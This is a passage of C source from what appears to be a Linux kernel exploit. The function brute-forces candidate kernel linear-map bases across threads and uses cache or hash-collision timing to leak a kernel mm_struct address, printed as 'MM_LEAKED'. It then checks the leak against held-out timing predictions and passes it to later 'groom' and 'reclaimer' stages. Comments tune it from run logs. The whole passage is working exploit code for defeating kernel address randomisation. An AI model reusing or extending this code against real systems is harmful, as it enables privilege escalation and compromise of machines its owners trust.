     * reproduces every constraint. */
    uint64_t want_span = (end && end > start) ? (end - start) : KS_LINEAR_SIZE;
    /* H6 (review): the device has 8 GiB, so a flat 2 GiB window can miss the
     * leaker's mm entirely.  Size the window from MemTotal as well as the
     * caller's range (capped so one boot's TCG scan stays bounded).
     * MemTotal was read ONCE before setuid and cached in g_mem_total_bytes;
     * retries must not depend on reopening /proc/meminfo after the uid drop. */
    if (g_mem_total_bytes && g_mem_total_bytes > want_span)
        want_span = g_mem_total_bytes;
    if (want_span < KS_LINEAR_SIZE)
        want_span = KS_LINEAR_SIZE;
    if (want_span > KS_LINEAR_MAX)
        want_span = KS_LINEAR_MAX;
    want_span = (want_span + g_mm_slab_bytes - 1) / g_mm_slab_bytes * g_mm_slab_bytes;

    unsigned base_count = (unsigned)((KS_LINEAR_BASE_MAX - KS_LINEAR_BASE_MIN) /
                                     KS_LINEAR_BASE_STEP) + 1;
    printf("[ks] searching %u candidate linear bases (%#llx..%#llx step %#llx), "
           "span %lluMB each\n", base_count,
           (unsigned long long)KS_LINEAR_BASE_MIN,
           (unsigned long long)KS_LINEAR_BASE_MAX,
           (unsigned long long)KS_LINEAR_BASE_STEP,
           (unsigned long long)(want_span >> 20));
    fflush(stdout);

    uint64_t slabs_per_base = want_span / g_mm_slab_bytes;
    enum { SEARCH_THREADS = 4 };
    pthread_t threads[SEARCH_THREADS];
    struct mm_search ranges[SEARCH_THREADS];
    int started[SEARCH_THREADS] = {0};

    uint64_t best = 0;
    int best_count = 0;
    uint64_t best_base = 0;

    for (unsigned b = 0; b < base_count; b++) {
        uint64_t base = KS_LINEAR_BASE_MIN + (uint64_t)b * KS_LINEAR_BASE_STEP;
        uint64_t total_slabs = slabs_per_base;

        for (unsigned i = 0; i < SEARCH_THREADS; i++) {
            ranges[i] = (struct mm_search) {
                .start = base,
                .first_slab = total_slabs * i / SEARCH_THREADS,
                .slab_count = total_slabs * (i + 1) / SEARCH_THREADS -
                              total_slabs * i / SEARCH_THREADS,
                .pile_addr = (uintptr_t)g_pile,
                .hits = cons,
                .hit_count = ncons,
                .best_mm = 0,
                .best_count = 0,
            };
            started[i] = 0;
            if (pthread_create(&threads[i], NULL, search_mm_range, &ranges[i]) == 0)
                started[i] = 1;
            else
                search_mm_range(&ranges[i]);
        }
        for (unsigned i = 0; i < SEARCH_THREADS; i++)
            if (started[i])
                pthread_join(threads[i], NULL);

        for (unsigned i = 0; i < SEARCH_THREADS; i++) {
            if (ranges[i].best_count > best_count) {
                best_count = ranges[i].best_count;
                best = ranges[i].best_mm;
                best_base = base;
            }
        }
        if (best_count == ncons) {
            printf("[ks] full match at base %#llx after %u/%u bases\n",
                   (unsigned long long)base, b + 1, base_count);
            break;
        }
    }
    (void)best_base;
    int model_ok = best && best_count >= KS_MIN_MATCHING && best_count == ncons;
    printf("[ks] best=%d/%d mm=%#llx\n", best_count, ncons,
           (unsigned long long)best);
    fflush(stdout);

    /* Predictive check: the constraints above were *fitted* to `best`, so
     * matching them proves little on its own.  Pick addresses that were never
     * used as constraints, split them by what the recovered mm predicts, and
     * measure.  If the model is right, predicted collisions stay slow while
     * predicted non-collisions stay fast.  A wrong mm scores near chance and
     * must not be handed to the reclaimer. */
    if (model_ok) {
        uint32_t predicted_hash = ks_hash(best, (uintptr_t)g_pile);
        enum { PRED_EACH = 24 };
        uint32_t *hit_addr[PRED_EACH], *miss_addr[PRED_EACH];
        int nhit = 0, nmiss = 0;
        for (int i = 1; i <= KS_SCAN && (nhit < PRED_EACH || nmiss < PRED_EACH); i++) {
            size_t off = candidate_offset((unsigned)i);
            uint32_t *p = (uint32_t *)((char *)arena + off);
            int used = 0;
            for (int j = 0; j < ncons; j++)
                if (cons[j].addr == (uintptr_t)p) { used = 1; break; }
            if (used) continue;
            if (ks_hash(best, (uintptr_t)p) == predicted_hash) {
                if (nhit < PRED_EACH) hit_addr[nhit++] = p;
            } else if (nmiss < PRED_EACH) {
                miss_addr[nmiss++] = p;
            }
        }
        /* The split is only 2*PRED_EACH measurements, so one noisy round -- a
         * host interrupt, a stray hrtimer -- can push predicted_miss below the
         * 75% bar and throw away a mm that matched 13/19 constraints
         * (work/logs/noshrink2-r1.log, noshrink2-r3.log).  Re-measuring is
         * cheap (48 probes), so give the split three rounds and stop at the
         * first clean one instead of letting one bad sample decide. */
        int ok_hit = 0, ok_miss = 0, hit_pct = 0, miss_pct = 0;
        int prediction_passed = 0;
        for (int round = 1; round <= 3 && !prediction_passed; round++) {
            ok_hit = 0;
            ok_miss = 0;
            for (int i = 0; i < nhit; i++)
                if (measure(hit_addr[i]) > slow_threshold) ok_hit++;
            for (int i = 0; i < nmiss; i++)
                if (measure(miss_addr[i]) <= slow_threshold) ok_miss++;
            hit_pct = nhit ? ok_hit * 100 / nhit : 0;
            miss_pct = nmiss ? ok_miss * 100 / nmiss : 0;
            printf("[ks] model predicted_hit=%d/%d (%d%%) predicted_miss=%d/%d "
                   "(%d%%) round %d\n",
                   ok_hit, nhit, hit_pct, ok_miss, nmiss, miss_pct, round);
            fflush(stdout);
            if (nhit >= 1 && nmiss >= 4 && hit_pct >= 75 && miss_pct >= 75)
                prediction_passed = 1;
        }

        /* If the scan already consumed every colliding address in the arena,
         * there is nothing left to predict with -- nhit is legitimately 0.
         * In that case fall back to the strength of the constraint set itself:
         * a mm that satisfies all 12 confirmed collisions is already very
         * unlikely by chance (each constraint holds for ~1/2048 of pointers),
         * and the miss side must still behave. */
        /* Acceptance is driven by how much *evidence* we have, not by hitting
         * an arbitrary sample count on each side.  Two things carry weight:
         *
         *   - the number of fitted constraints (each holds for ~1/2048 of
         *     pointers, so 6 constraints are already ~1.5e19:1);
         *   - the predictive split, whatever its size, as long as it is not
         *     contradicted.
         *
         * Requiring nhit >= 4 was wrong and cost a real, fully-verified mm:
         * in work/logs/reclaim-r28e.log the scan had already collected every
         * colliding address into `cons`, leaving exactly one spare hit, which
         * still measured 100% while all 24 predicted misses measured 100%.
         * That is a passed verification, not a failed one. */
        int have_prediction = (nhit >= 1 && nmiss >= 4);
        int prediction_ok = have_prediction && prediction_passed;
        int constraints_ok = ncons >= KS_MIN_CONFIRMED;
        /* A full match on many constraints outweighs a noisy prediction.
         *
         * Each constraint holds for ~1/2048 of candidate pointers, so matching
         * all 14 of them by chance is ~2048^14.  The prediction split, by
         * contrast, is measured under whatever load the machine happens to be
         * under: r50-take-r26.log shows "hrtimer: interrupt took 42430480 ns"
         * (42 ms) and predicted_miss dropping to 14/24 = 58%, which failed the
         * 75% bar and threw away a mm that matched 14/14.  Rejecting on that is
         * letting scheduler noise overrule the constraint set. */
        int full_match = (best_count >= ncons && ncons >= 8);
        if (have_prediction && !prediction_ok && !full_match) {
            printf("[ks] model verification FAILED (prediction contradicted), "
                   "rejecting mm\n");
            model_ok = 0;
        } else if (!constraints_ok) {
            printf("[ks] too few constraints (%d < %d), rejecting mm\n",
                   ncons, KS_MIN_CONFIRMED);
            model_ok = 0;
        } else {
            printf("[ks] model accepted: %d constraints, prediction %s%s\n",
                   ncons, have_prediction ? "confirmed" : "unavailable",
                   (have_prediction && !prediction_ok && full_match)
                       ? " (overridden by full match)" : "");
        }
    }

    if (model_ok) {
        /* Transient scan data is no longer needed.  Keep g_pile and the
         * phase-C waiter threads: the parked leaker must keep its mm alive
         * until the parent kills it (A-last).  Publish success only after the
         * cleanup so the parent cannot start the groom mid-cleanup. */
        free(slow);
        free(cand);
        free(cons);
        munmap(arena, arena_len);
        /* R6 K1: join the 1024 waiter threads now (leader remains parked with
         * its mm) so the later A kill does not dump 1024 order-2 stacks at
         * once during the fixed window. */
        drop_pile();
        if (g_shared_mm_result && g_shared_mm_state) {
            *g_shared_mm_result = best;
            __atomic_store_n(g_shared_mm_state, 1, __ATOMIC_RELEASE);
        }
        printf("[ks] MM_LEAKED=%#llx\n", (unsigned long long)best);
    } else {
        drop_pile();
        free(slow);
        free(cand);
        free(cons);
        munmap(g_pile, KS_PAGE);
        munmap(arena, arena_len);
        g_pile = NULL;
        if (g_shared_mm_state)
            __atomic_store_n(g_shared_mm_state, -1, __ATOMIC_RELEASE);
        printf("[ks] candidate rejected\n");
    }
    return 0;
}
